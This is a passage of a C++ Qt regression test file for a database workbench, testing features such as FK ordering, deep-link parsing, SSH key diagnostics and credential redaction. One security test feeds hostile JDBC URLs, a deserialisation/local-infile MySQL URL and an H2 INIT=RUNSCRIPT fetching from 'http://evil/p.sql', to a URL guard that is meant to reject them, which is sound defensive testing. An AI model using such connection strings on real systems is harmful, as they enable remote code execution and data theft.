        quesail::TableColumn oraByteCol;
        oraByteCol.name = QStringLiteral("title");
        oraByteCol.type = QStringLiteral("VARCHAR2(6 BYTE)");
        const QString clampedOra = quesail::clampGeneratedTextForColumn(
            QStringLiteral("你好世界"), oraByteCol, quesail::DatabaseKind::Oracle);
        QCOMPARE(clampedOra, QStringLiteral("你好")); // 2 chars * 3 UTF-8 bytes = 6 bytes

        quesail::TableColumn charCol;
        charCol.name = QStringLiteral("code");
        charCol.type = QStringLiteral("VARCHAR(4)");
        QCOMPARE(quesail::clampGeneratedTextForColumn(
                     QStringLiteral("ABCDEF"), charCol, quesail::DatabaseKind::MySQL),
                 QStringLiteral("ABCD"));

        quesail::TableDefinition parentTbl, childTbl;
        parentTbl.node.object = QStringLiteral("customers");
        childTbl.node.object = QStringLiteral("invoices");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_inv_cust");
        fk.referenceTable = QStringLiteral("customers");
        fk.enabled = true;
        childTbl.objects << fk;
        QCOMPARE(quesail::orderTablesForDataGeneration({childTbl, parentTbl}),
                 (QStringList{QStringLiteral("customers"), QStringLiteral("invoices")}));
    }
}

void WorkbenchRegressionTest::testSprintXBugFixesAndRegressions() {
    // X1 regression: FK cycle detected cleanly without losing tables
    {
        quesail::TableDefinition a, b;
        a.node.object = QStringLiteral("table_a");
        b.node.object = QStringLiteral("table_b");
        quesail::TableObject fkA, fkB;
        fkA.kind = quesail::TableObjectKind::ForeignKey;
        fkA.referenceTable = QStringLiteral("table_b");
        fkA.enabled = true;
        fkB.kind = quesail::TableObjectKind::ForeignKey;
        fkB.referenceTable = QStringLiteral("table_a");
        fkB.enabled = true;
        a.objects << fkA;
        b.objects << fkB;

        const auto order = quesail::orderTablesForSqlExport({a, b});
        QVERIFY(order.hasCycles);
        QCOMPARE(order.orderedIndices.size(), 2);
        QCOMPARE(order.cycleTables.size(), 2);
    }

    // X2 regression: Reject invalid cluster redirect slots/ports and unrelated error lines
    {
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 16384 127.0.0.1:6379")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 100 127.0.0.1:0")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("ASK 100 127.0.0.1:70000")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("ERR syntax error")).isValid());
        QVERIFY(!quesail::shouldFollowRedisRedirect(-1, 5));
        QVERIFY(!quesail::shouldFollowRedisRedirect(5, 5));
    }

    // X5 regression: Unsafe statements force sequential fallback with reason
    {
        const auto writeBatch = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("SELECT 1; UPDATE users SET active = false;"));
        QVERIFY(!writeBatch.eligibleForParallel);
        QCOMPARE(writeBatch.recommendedWorkers, 1);
        QVERIFY(!writeBatch.fallbackReason.isEmpty());

        const auto selectInto = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("SELECT 1; SELECT * INTO tmp_t FROM users;"));
        QVERIFY(!selectInto.eligibleForParallel);

        const auto pragmaSet = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::SQLite,
            QStringLiteral("PRAGMA table_info('users'); PRAGMA foreign_keys = ON;"));
        QVERIFY(!pragmaSet.eligibleForParallel);
    }

    // X6 regression: Warn & ignore sensitive credential fields and duplicate step IDs on import
    {
        const QJsonObject taintedBundle{
            {QStringLiteral("formatVersion"), 1},
            {QStringLiteral("pipelines"), QJsonArray{
                QJsonObject{
                    {QStringLiteral("id"), QStringLiteral("p1")},
                    {QStringLiteral("name"), QStringLiteral("Imported")},
                    {QStringLiteral("password"), QStringLiteral("do-not-trust")},
                    {QStringLiteral("steps"), QJsonArray{
                        QJsonObject{{QStringLiteral("id"), QStringLiteral("dup")}, {QStringLiteral("connectionId"), QStringLiteral("")}},
                        QJsonObject{{QStringLiteral("id"), QStringLiteral("dup")}, {QStringLiteral("connectionId"), QStringLiteral("c2")}}
                    }}
                }
            }}
        };
        QStringList warnings;
        const auto imported = quesail::importAutomationPipelinesBundle(taintedBundle, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.first().steps.size(), 2);
        QCOMPARE(imported.first().steps.at(1).id, QStringLiteral("dup_2"));
        QVERIFY(warnings.size() >= 3);
    }

    // X9: Dialect-aware Copy-as-SQL literal formatting for BYTEA / VARBINARY / RAW / BIT
    {
        const QByteArray bytes = QByteArray::fromHex("deadbeef");
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("'\\xdeadbeef'::bytea"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0xdeadbeef"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::Oracle),
                 QStringLiteral("HEXTORAW('deadbeef')"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'deadbeef'"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(QByteArray::fromHex("01"), quesail::DatabaseKind::MySQL, QStringLiteral("BIT(1)")),
                 QStringLiteral("0x01"));

        QTableView grid;
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("payload")};
        qr.columnTypes = {QStringLiteral("int4"), QStringLiteral("bytea")};
        qr.rows = {{QVariant(7), QByteArray::fromHex("cafe")}};
        model.setResult(qr);
        grid.setModel(&model);
        grid.setProperty("quesailDialect", int(quesail::DatabaseKind::PostgreSQL));
        grid.setProperty("quesailTableName", QStringLiteral("events"));
        grid.selectRow(0);
        const QString sql = quesail::ui::resultSelectionSqlInsert(&grid);
        QVERIFY(sql.contains(QStringLiteral("'\\xcafe'::bytea")));
    }

    // X10 (TablePlus#3355 + #3334): Header-magic format & local database detection without extensions
    {
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("PAR1xxxx")),
                 quesail::LocalFileFormat::Parquet);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArray("\x50\x4b\x03\x04", 4)),
                 quesail::LocalFileFormat::Xlsx);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("{\"a\":1}\n{\"a\":2}\n")),
                 quesail::LocalFileFormat::Ndjson);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("[{\"a\":1}]")),
                 quesail::LocalFileFormat::Json);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("col1\tcol2\n1\t2\n")),
                 quesail::LocalFileFormat::Tsv);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString sqliteNoExt = dir.filePath(QStringLiteral("dump.dat"));
        {
            QFile f(sqliteNoExt);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArray("SQLite format 3\0header", 22));
        }
        QCOMPARE(quesail::detectLocalDatabaseFileKind(sqliteNoExt), quesail::DatabaseKind::SQLite);

        const QString duckNoExt = dir.filePath(QStringLiteral("analytics.bin"));
        {
            QFile f(duckNoExt);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArray("\x00\x00\x00\x00\x00\x00\x00\x00" "DUCK\x00\x00\x00\x00", 16));
        }
        QCOMPARE(quesail::detectLocalDatabaseFileKind(duckNoExt), quesail::DatabaseKind::DuckDb);
    }
}

void WorkbenchRegressionTest::testSprintYFeatures() {
    // Y1 (dbeaver#21600) + Y8 (dbeaver#6861): OS light/dark theme auto-sync & multi-result layout persistence
    {
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("system"), true), quesail::ui::ThemeMode::Dark);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("system"), false), quesail::ui::ThemeMode::Light);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("auto"), true), quesail::ui::ThemeMode::Dark);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("dark"), false), quesail::ui::ThemeMode::Dark);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.themeMode = QStringLiteral("system");
        saved.multiResultLayout = QStringLiteral("vertical");
        saveApplicationSettings(settingsPath, saved);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QCOMPARE(loaded.themeMode, QStringLiteral("system"));
        QCOMPARE(loaded.multiResultLayout, QStringLiteral("vertical"));
    }

    // Y2 (dbeaver#9964): UUID primary-key WHERE predicate builder across dialects
    {
        quesail::TableColumn col;
        col.name = QStringLiteral("id");
        col.type = QStringLiteral("uuid");
        const QString sample = QStringLiteral("550E8400-E29B-41D4-A716-446655440000");

        QVERIFY(quesail::isUuidColumnType(col.type));
        QVERIFY(quesail::isUuidColumnType(QStringLiteral("uniqueidentifier")));
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(col, sample, quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("\"id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid"));
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(col, sample, quesail::DatabaseKind::SQLServer),
                 QStringLiteral("[id] = CAST('550e8400-e29b-41d4-a716-446655440000' AS UNIQUEIDENTIFIER)"));

        quesail::TableColumn oraCol;
        oraCol.name = QStringLiteral("guid_col");
        oraCol.type = QStringLiteral("RAW(16)");
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(oraCol, sample, quesail::DatabaseKind::Oracle),
                 QStringLiteral("\"guid_col\" = HEXTORAW('550E8400E29B41D4A716446655440000')"));
    }

    // Y3 (TablePlus#1593): Deep-link quesail:// URI builder & parser
    {
        quesail::DeepLinkTarget target;
        target.action = QStringLiteral("table");
        target.connection = QStringLiteral("prod-pg");
        target.database = QStringLiteral("shop");
        target.schema = QStringLiteral("public");
        target.table = QStringLiteral("orders");
        target.primaryKey = QStringLiteral("42");

        const QString uri = quesail::buildQuesailDeepLink(target);
        QVERIFY(uri.startsWith(QStringLiteral("quesail://table?")));

        QString err;
        const auto parsed = quesail::parseQuesailDeepLink(uri, &err);
        QVERIFY2(parsed.has_value(), qPrintable(err));
        QCOMPARE(parsed->action, QStringLiteral("table"));
        QCOMPARE(parsed->connection, QStringLiteral("prod-pg"));
        QCOMPARE(parsed->database, QStringLiteral("shop"));
        QCOMPARE(parsed->schema, QStringLiteral("public"));
        QCOMPARE(parsed->table, QStringLiteral("orders"));
        QCOMPARE(parsed->primaryKey, QStringLiteral("42"));
    }

    // Y4 (dbeaver#9414): Smart Home (POS1) indentation-toggle navigation in SqlEditor
    {
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 8), 4);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 4), 0);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 0), 4);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("   "), 2), 0);

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("    SELECT id FROM users;"));
        auto cursor = editor.textCursor();
        cursor.setPosition(12);
        editor.setTextCursor(cursor);
        editor.moveCursorSmartHome();
        QCOMPARE(editor.textCursor().positionInBlock(), 4);
        editor.moveCursorSmartHome();
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
    }

    // Y5 (pgadmin4#9090): Valid unencrypted OpenSSH private key preflight check
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString keyPath = dir.filePath(QStringLiteral("id_ed25519"));
        {
            QFile f(keyPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\n-----END OPENSSH PRIVATE KEY-----\n");
            f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        }
        const auto diag = quesail::diagnoseSshPrivateKeyFile(keyPath, false);
        QCOMPARE(diag.code, quesail::SshKeyDiagnosticCode::Ok);
        QVERIFY(diag.usable);
    }

    // Y6 (dbeaver#38133): Fast multi-column result quick filter expression evaluator
    {
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("status"), QStringLiteral("amount"), QStringLiteral("note")};
        res.rows = {
            {1, QStringLiteral("paid"), 150.5, QStringLiteral("VIP order")},
            {2, QStringLiteral("cancelled"), 40.0, QVariant()},
            {3, QStringLiteral("paid"), 80.0, QStringLiteral("normal")},
        };
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("status:paid amount:>100")),
                 (QVector<int>{0}));
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("!cancelled")),
                 (QVector<int>{0, 2}));
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("note:null")),
                 (QVector<int>{1}));
    }

    // Y7 (dbeaver#10235): Environment accent color & WorkspaceTabs per-tab accent binding
    {
        const QColor prodRed = quesail::ui::tabAccentColorForEnvironment(quesail::ConnectionEnvironment::Production, false);
        const QColor unspec = quesail::ui::tabAccentColorForEnvironment(quesail::ConnectionEnvironment::Unspecified, false);
        QVERIFY(prodRed.isValid());
        QVERIFY(!unspec.isValid());

        quesail::ui::WorkspaceTabs tabs;
        auto* pane = new QWidget(&tabs);
        const int idx = tabs.insertWorkspace(pane, QIcon(), QStringLiteral("prod_query"));
        tabs.setTabAccentColor(idx, prodRed);
        QCOMPARE(tabs.tabAccentColor(idx), prodRed);
    }

    // Y9 (TablePlus#1324): Data compare Markdown report formatter
    {
        quesail::DataCompareResult diffRes;
        diffRes.columns = {QStringLiteral("id"), QStringLiteral("status")};
        diffRes.keyColumns = {QStringLiteral("id")};
        diffRes.identicalCount = 10;
        diffRes.differentCount = 1;
        quesail::DataRowDiff d;
        d.kind = quesail::DataRowDiffKind::Different;
        d.keyValues = {101};
        d.sourceValues = {101, QStringLiteral("paid")};
        d.targetValues = {101, QStringLiteral("pending")};
        d.changedColumns = {1};
        diffRes.diffs << d;

        const QString md = quesail::formatDataCompareReportMarkdown(diffRes, QStringLiteral("src_db"), QStringLiteral("dst_db"));
        QVERIFY(md.contains(QStringLiteral("字段差异 1 行")));
        QVERIFY(md.contains(QStringLiteral("status: paid -> pending")));
    }

    // Y10: Query history export to SQL & JSON
    {
        quesail::QueryHistoryEntry entry;
        entry.executedAtUtcMs = 1700000000000LL;
        entry.connectionName = QStringLiteral("Analytics");
        entry.driver = quesail::DatabaseKind::PostgreSQL;
        entry.database = QStringLiteral("warehouse");
        entry.status = quesail::QueryHistoryStatus::Succeeded;
        entry.durationMs = 42;
        entry.sql = QStringLiteral("SELECT count(*) FROM events");

        const QString sql = quesail::exportQueryHistorySql({entry});
        QVERIFY(sql.contains(QStringLiteral("-- [2023-11-14T22:13:20Z] Analytics / warehouse (succeeded, 42 ms)")));
        QVERIFY(sql.contains(QStringLiteral("SELECT count(*) FROM events;")));

        const QJsonDocument doc = QJsonDocument::fromJson(quesail::exportQueryHistoryJson({entry}));
        QVERIFY(doc.isObject());
        QCOMPARE(doc.object().value(QStringLiteral("entries")).toArray().size(), 1);
    }
}

void WorkbenchRegressionTest::testSprintYBugFixesAndRegressions() {
    // Y2 regression (dbeaver#9964): buildSafeRowDeleteSql formats PostgreSQL UUID PK cleanly
    {
        quesail::TableDefinition schema;
        schema.node.kind = QStringLiteral("table");
        schema.node.schema = QStringLiteral("public");
        schema.node.object = QStringLiteral("sessions");
        quesail::TableColumn pkCol;
        pkCol.name = QStringLiteral("session_id");
        pkCol.type = QStringLiteral("uuid");
        pkCol.primaryKey = 1;
        schema.columns << pkCol;

        quesail::DataRowChange change;
        change.state = quesail::DataRowState::Deleted;
        change.original = {QStringLiteral("550E8400-E29B-41D4-A716-446655440000")};

        const QString delSql = quesail::buildSafeRowDeleteSql(quesail::DatabaseKind::PostgreSQL, schema, change, false);
        QVERIFY(delSql.contains(QStringLiteral("\"session_id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid")));
    }

    // Y3 security regression: Reject credentials in quesail:// deep links & foreign schemes
    {
        QString err;
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("quesail://alice:secret@open?connection=prod"), &err).has_value());
        QVERIFY(!err.isEmpty());
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("quesail://open?connection=prod&password=123"), &err).has_value());
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("https://example.com/open?connection=prod"), &err).has_value());
    }

    // Y5 diagnostics regression (pgadmin4#9090): PPK, passphrase-locked PEM, missing & garbage key files
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(dir.filePath(QStringLiteral("missing_key"))).code,
                 quesail::SshKeyDiagnosticCode::NotFound);

        const QString ppkPath = dir.filePath(QStringLiteral("putty.ppk"));
        {
            QFile f(ppkPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("PuTTY-User-Key-File-2: ssh-rsa\n");
        }
        const auto ppkDiag = quesail::diagnoseSshPrivateKeyFile(ppkPath);
        QCOMPARE(ppkDiag.code, quesail::SshKeyDiagnosticCode::PuttyPpkUnsupported);
        QVERIFY(!ppkDiag.usable);

        const QString encPath = dir.filePath(QStringLiteral("enc.pem"));
        {
            QFile f(encPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-----BEGIN ENCRYPTED PRIVATE KEY-----\nMII...\n-----END ENCRYPTED PRIVATE KEY-----\n");
            f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        }
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(encPath, false).code,
                 quesail::SshKeyDiagnosticCode::PassphraseRequired);
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(encPath, true).code,
                 quesail::SshKeyDiagnosticCode::Ok);
    }

    // Y10 security regression: Exported history SQL & JSON redact credential literals
    {
        quesail::QueryHistoryEntry sensitive;
        sensitive.executedAtUtcMs = 1700000000000LL;
        sensitive.sql = QStringLiteral("ALTER USER bob IDENTIFIED BY 'SuperSecret99!'");
        const QString sql = quesail::exportQueryHistorySql({sensitive});
        const QByteArray json = quesail::exportQueryHistoryJson({sensitive});
        QVERIFY(!sql.contains(QStringLiteral("SuperSecret99!")));
        QVERIFY(!json.contains("SuperSecret99!"));
    }
}

void WorkbenchRegressionTest::testSprintZFeatures() {
    // Z1 (dbeaver#18965 + dbeaver#36487): IANA canonical timezone normalization
    {
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Asia/Calcutta")), QStringLiteral("Asia/Kolkata"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("europe/kiev")), QStringLiteral("Europe/Kyiv"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Etc/UTC")), QStringLiteral("UTC"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Asia/Shanghai")), QStringLiteral("Asia/Shanghai"));
    }

    // Z2 (TablePlus#1118): Check Constraints summary & ALTER ADD CHECK SQL extractor
    {
        quesail::ConnectionProfile profile;
        profile.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("orders");
        quesail::TableObject chkNamed;
        chkNamed.kind = quesail::TableObjectKind::Check;
        chkNamed.name = QStringLiteral("chk_positive_total");
        chkNamed.expression = QStringLiteral("total >= 0");
        chkNamed.enabled = false;
        quesail::TableObject chkAnon;
        chkAnon.kind = quesail::TableObjectKind::Check;
        chkAnon.expression = QStringLiteral("qty > 0");
        tbl.objects << chkNamed << chkAnon;

        const auto checks = quesail::extractCheckConstraintSummaries(profile, tbl);
        QCOMPARE(checks.size(), 2);
        QVERIFY(checks.at(0).alterAddSql.contains(QStringLiteral("ADD CONSTRAINT `chk_positive_total` CHECK (total >= 0) NOT ENFORCED")));
        QVERIFY(checks.at(1).alterAddSql.contains(QStringLiteral("ADD CHECK (qty > 0)")));
    }

    // Z3 (dbeaver#11140): Default composite PK ORDER BY policy
    {
        quesail::TableDefinition schema;
        quesail::TableColumn colTenant;
        colTenant.name = QStringLiteral("tenant_id");
        colTenant.primaryKey = 2;
        quesail::TableColumn colId;
        colId.name = QStringLiteral("id");
        colId.primaryKey = 1;
        quesail::TableColumn colName;
        colName.name = QStringLiteral("name");
        schema.columns << colTenant << colId << colName;

        const auto ascOrder = quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::Ascending);
        QCOMPARE(ascOrder.size(), 2);
        QCOMPARE(ascOrder.at(0).column, QStringLiteral("id"));
        QVERIFY(!ascOrder.at(0).descending);
        QCOMPARE(ascOrder.at(1).column, QStringLiteral("tenant_id"));
        QVERIFY(!ascOrder.at(1).descending);

        const auto descOrder = quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::Descending);
        QCOMPARE(descOrder.size(), 2);
        QVERIFY(descOrder.at(0).descending);
        QVERIFY(quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::None).isEmpty());
    }

    // Z4 (TablePlus#338 + Sequel-Ace#1693): Auto-refresh presets & safe clamp
    {
        const auto presets = quesail::autoRefreshIntervalPresets();
        QVERIFY(presets.size() >= 5);
        QCOMPARE(presets.first().intervalMs, 0);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(0), 0);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(100), 1000);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(5000), 5000);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(99999999), 3600000);
    }

    // Z5 (dbeaver#4738): Headless SQL file preflight summary
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString roPath = dir.filePath(QStringLiteral("report.sql"));
        {
            QFile f(roPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;\nSHOW TABLES;\nSELECT * FROM orders;\n");
        }
        const auto roSummary = quesail::inspectSqlFilePreflight(roPath, quesail::DatabaseKind::MySQL, 2);
        QVERIFY2(roSummary.error.isEmpty(), qPrintable(roSummary.error));
        QCOMPARE(roSummary.statementCount, 3);
        QVERIFY(!roSummary.hasWriteOrDdl);
        QVERIFY(!roSummary.hasClientDirectives);
        QCOMPARE(roSummary.previewStatements.size(), 2);

        const QString ddlPath = dir.filePath(QStringLiteral("migrate.sql"));
        {
            QFile f(ddlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;\nDROP TABLE old_logs;\n");
        }
        const auto ddlSummary = quesail::inspectSqlFilePreflight(ddlPath, quesail::DatabaseKind::MySQL);
        QCOMPARE(ddlSummary.statementCount, 2);
        QVERIFY(ddlSummary.hasWriteOrDdl);
    }

    // Z6 (ardm#1165): Redis Cluster INFO keyspace aggregator
    {
        const QString node1 = QStringLiteral("# Keyspace\ndb0:keys=100,expires=10,avg_ttl=500\ndb1:keys=20,expires=0\n");
        const QString node2 = QStringLiteral("# Keyspace\ndb0:keys=250,expires=25,avg_ttl=700\n");
        const auto cluster = quesail::aggregateRedisClusterKeyCounts({node1, node2});
        QCOMPARE(cluster.nodeCount, 2);
        QCOMPARE(cluster.totalKeys, qint64(370));
        QCOMPARE(cluster.totalExpires, qint64(35));
        QCOMPARE(cluster.databases.size(), 2);
        QCOMPARE(cluster.databases.at(0).keys, qint64(350));
    }

    // Z7 (TablePlus#193): Team Sync diff summary Markdown report
    {
        QVector<quesail::TeamDiffItem> diffs;
        diffs.push_back({QStringLiteral("connection"), QStringLiteral("c1"), QStringLiteral("Prod PG"),
                         quesail::TeamDiffKind::Modified, QStringLiteral("host=old"), QStringLiteral("host=new")});
        diffs.push_back({QStringLiteral("snippet"), QStringLiteral("s1"), QStringLiteral("Top Queries"),
                         quesail::TeamDiffKind::OnlyRemote, {}, QStringLiteral("SELECT *")});
        const QString md = quesail::formatTeamDiffSummaryMarkdown(diffs);
        QVERIFY(md.contains(QStringLiteral("仅远端 1 项")));
        QVERIFY(md.contains(QStringLiteral("冲突变更 1 项")));
        QVERIFY(md.contains(QStringLiteral("Prod PG")));
        QVERIFY(md.contains(QStringLiteral("Top Queries")));
    }

    // Z8 (dbeaver#6064 + Sequel-Ace#1227): Multi-line batch transforms
    {
        const QString raw = QStringLiteral("alice\nbob\nalice\n  \ncharlie's");
        const QString quoted = SqlEditor::transformSelectedLines(
            QStringLiteral("a\nO'Brien\n\n"), SqlEditor::LineTransformMode::QuoteSingle);
        QCOMPARE(quoted, QStringLiteral("'a'\n'O''Brien'\n\n"));

        const QString noEmpty = SqlEditor::transformSelectedLines(raw, SqlEditor::LineTransformMode::RemoveEmptyLines);
        const QString dedup = SqlEditor::transformSelectedLines(noEmpty, SqlEditor::LineTransformMode::DeduplicateLines);
        QCOMPARE(dedup, QStringLiteral("alice\nbob\ncharlie's"));

        const QString sorted = SqlEditor::transformSelectedLines(
            QStringLiteral("zeta\nAlpha\nbeta"), SqlEditor::LineTransformMode::SortAscending);
        QCOMPARE(sorted, QStringLiteral("Alpha\nbeta\nzeta"));
    }
}

void WorkbenchRegressionTest::testSprintZBugFixesAndRegressions() {
    // Z5 regression: Client directives detection & missing file handling
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString psqlPath = dir.filePath(QStringLiteral("client.sql"));
        {
            QFile f(psqlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("\\i schema.sql\nSELECT 1;\n");
        }
        const auto s = quesail::inspectSqlFilePreflight(psqlPath, quesail::DatabaseKind::PostgreSQL);
        QVERIFY(s.hasClientDirectives);
        QVERIFY(s.hasWriteOrDdl);

        const auto missing = quesail::inspectSqlFilePreflight(dir.filePath(QStringLiteral("missing.sql")),
                                                               quesail::DatabaseKind::SQLite);
        QVERIFY(!missing.error.isEmpty());
    }

    // Z9 regression (Sequel-Ace#1806 + dbeaver#7693): Session context drift detection
    {
        const auto pgDrift = quesail::detectSessionContextDrift(
            {QStringLiteral("app"), QStringLiteral("public")},
            {QStringLiteral("app"), QStringLiteral("audit")},
            quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgDrift.hasDrift());
        QVERIFY(!pgDrift.databaseChanged);
        QVERIFY(pgDrift.schemaChanged);
        QVERIFY(pgDrift.summary.contains(QStringLiteral("audit")));

        const auto mysqlCaseSame = quesail::detectSessionContextDrift(
            {QStringLiteral("ShopDB"), {}},
            {QStringLiteral("shopdb"), {}},
            quesail::DatabaseKind::MySQL);
        QVERIFY(!mysqlCaseSame.hasDrift());

        const auto pgCaseDiff = quesail::detectSessionContextDrift(
            {QStringLiteral("ShopDB"), {}},
            {QStringLiteral("shopdb"), {}},
            quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgCaseDiff.hasDrift());
    }

    // Z10 security regression (Chat2DB#370 + ardm#294): JDBC gadget URL guard & TLS SNI validation
    {
        QStringList findings;
        QVERIFY(!quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:mysql://evil:3306/db?autoDeserialize=true&allowLoadLocalInfile=true"), &findings));
        QCOMPARE(findings.size(), 2);

        QVERIFY(!quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:h2:mem:test;INIT%3DRUNSCRIPT%20FROM%20'http://evil/p.sql'"), &findings));
        QVERIFY(findings.contains(QStringLiteral("INIT=RUNSCRIPT")));

        QVERIFY(quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:postgresql://db.internal:5432/app?sslmode=verify-full"), &findings));
        QVERIFY(findings.isEmpty());

        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("127.0.0.1")), QString());
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("[::1]")), QString());
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("redis.internal")), QStringLiteral("redis.internal"));
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("10.0.0.8"), QStringLiteral("tls.redis.example")),
                 QStringLiteral("tls.redis.example"));
    }
}

void WorkbenchRegressionTest::testSprintAAFeatures() {
    // AA1 (primary-mirror#17001): Oracle comment DDL & CHAR/BYTE character type formatter
    {
        quesail::ConnectionProfile oraProfile;
        oraProfile.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode node;
        node.schema = QStringLiteral("APP");
        node.object = QStringLiteral("ORDERS");
        QCOMPARE(quesail::oracleCommentDdl(oraProfile, node, QStringLiteral("remark"), QStringLiteral("O'Brien note")),
                 QStringLiteral("COMMENT ON COLUMN \"APP\".\"ORDERS\".\"remark\" IS 'O''Brien note'"));
        QCOMPARE(quesail::formatOracleCharacterType(QStringLiteral("VARCHAR2"), 64, QStringLiteral("C")),
                 QStringLiteral("VARCHAR2(64 CHAR)"));
        QCOMPARE(quesail::formatOracleCharacterType(QStringLiteral("VARCHAR2"), 32, QStringLiteral("B")),
                 QStringLiteral("VARCHAR2(32 BYTE)"));
    }

    // AA2 (primary-mirror#16978): Deduplicated ORDER BY sort-term normalizer
    {
        const QVector<quesail::DataSortTerm> raw{
            {QStringLiteral("id"), false},
            {QStringLiteral("created_at"), false},
            {QStringLiteral("ID"), true}
        };
        const auto norm = quesail::normalizeDataSortTerms(raw);
        QCOMPARE(norm.size(), 2);
        QCOMPARE(norm.at(0).column, QStringLiteral("id"));
        QVERIFY(norm.at(0).descending);
        QCOMPARE(norm.at(1).column, QStringLiteral("created_at"));
    }

    // AA3 (primary-mirror#16928): Rqlite HTTP/HTTPS endpoint URL normalizer
    {
